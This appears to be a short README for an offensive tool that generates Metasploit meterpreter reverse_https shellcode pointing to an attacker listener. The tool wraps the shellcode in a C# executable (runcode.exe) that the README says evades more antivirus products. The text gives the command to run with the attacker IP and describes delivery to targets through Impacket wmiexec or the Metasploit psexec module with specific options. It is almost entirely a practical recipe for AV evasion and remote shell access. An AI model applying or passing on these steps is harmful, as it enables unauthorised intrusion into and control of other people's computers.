This is not something that i have tested very extensively, but it seems to work and is very convenient.

Take the Python script (generate_payload.py) and run it on Kali linux 2 by specifying the IP address on which your listener is running on.The python script takes as input `textgen.cs` to generate test1.txt. Copy test1.txt and runcode.exe to the target machine and execute runcode.exe. 
runcode.exe is constant as of now; the scripts checks for the existence of `runcode.exe` in the directory and creates it if necessary. The input for that is `runcode.cs`
 
`python generate_payload.py 10.1.1.2`

The script defaults to generate the msf shellcode for (windows/x64/meterpreter/reverse_https) on the port 8443. You can try and modify the script to use the payload of your choice.

This method gets past more AVs than when the shellcode is simply copied to the Csharp script and built into an exe.

**Delivery options**

[Wmiexec from Impacket](https://github.com/CoreSecurity/impacket/blob/impacket_0_9_13/examples/wmiexec.py)
Great tool that can be used to upload the exe from the attacker's machine and also run it. Setup a corresponding msf listener on your machine.

or

MSF psexec module by using `set EXE::CUSTOM option`. (set it to the location of the exe). One should also remember to do `set target 2`. So that psexec tries for the old upload and execute option rather than the powershell option. (remember powershell invocations were being completely blocked by the AV). This method was not very reliable as the shell was getting closed often.

psexec.py was being detected as malicious.